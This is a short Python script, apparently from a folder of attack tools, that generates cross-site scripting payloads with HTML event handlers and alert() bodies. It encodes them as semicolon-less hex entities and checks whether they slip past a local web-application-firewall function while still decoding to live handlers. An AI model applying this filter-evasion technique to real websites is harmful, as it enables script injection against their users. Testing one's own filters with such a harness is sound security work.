import sys
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "攻击工具"))
import waf
import html


def enc(s):
    return "".join(f"&#x{ord(c):x}" for c in s)


handlers = ["onerror", "onload", "onfocus", "ontoggle", "onsubmit",
            "onclick", "oninput", "onblur", "onchange", "onkeyup"]
bodies = ["alert(1)", "alert(2)", "alert(7)", "alert(9)", "alert(88)"]
okc = 0
for i in range(20):
    p = enc(handlers[i % len(handlers)] + "=" + bodies[i % len(bodies)])
    d = p
    for _ in range(3):
        d = html.unescape(d)
    good = ("onerror" in d.lower() or "onload" in d.lower() or "onfocus" in d.lower()
            or "ontoggle" in d.lower()) and not waf.waf_xss(p)
    okc += good
    if not good:
        print("BAD", repr(d))
print("ok", okc, "/20")
